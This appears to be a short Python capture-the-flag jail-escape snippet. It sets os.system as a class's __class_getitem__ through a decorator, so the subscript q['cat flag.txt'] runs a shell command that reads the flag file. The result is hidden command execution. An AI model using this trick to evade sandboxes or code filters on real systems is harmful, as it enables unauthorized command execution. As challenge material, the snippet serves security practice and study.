def b_sys(fn):
    class S:
        __class_getitem__ = os.system
    return S

@b_sys
def q(): pass

q["cat flag.txt"]
